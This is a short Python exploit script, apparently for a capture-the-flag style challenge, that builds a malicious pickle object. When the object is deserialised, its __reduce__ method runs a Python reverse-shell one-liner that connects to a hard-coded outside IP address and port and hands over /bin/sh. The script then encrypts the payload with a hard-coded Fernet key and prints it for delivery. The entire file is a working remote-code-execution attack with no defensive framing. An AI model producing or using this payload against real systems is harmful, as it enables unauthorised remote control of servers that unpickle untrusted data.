import pickle, os, subprocess
from cryptography.fernet import Fernet

# key = "AVZtRo8WZ91RGGOXfi0Rb7mIzBju6eZ9_W_Gys9chLE="
key = "E-LfaRyL541TMZPAO1wJ5x4eVMkp7oRoJxqEZAoSsVs="

LHOST = '134.199.165.249'
LPORT = '9999'
cmd = f"import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('{LHOST}',{LPORT}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import subprocess;subprocess.call(['/bin/sh','-i'])"

class Evil(object):
    def __reduce__(self):
        return (os.system,(f'python3 -c "{cmd}"',))
    
    
recipe = {
    'recipe_name': 'heheheheh',
    'ingredients': 'hehehehehe',
    'secret_ingredient': 'heheheh'
}

pickled = pickle.dumps(Evil())
encrypted = Fernet(key).encrypt(pickled)
print(encrypted)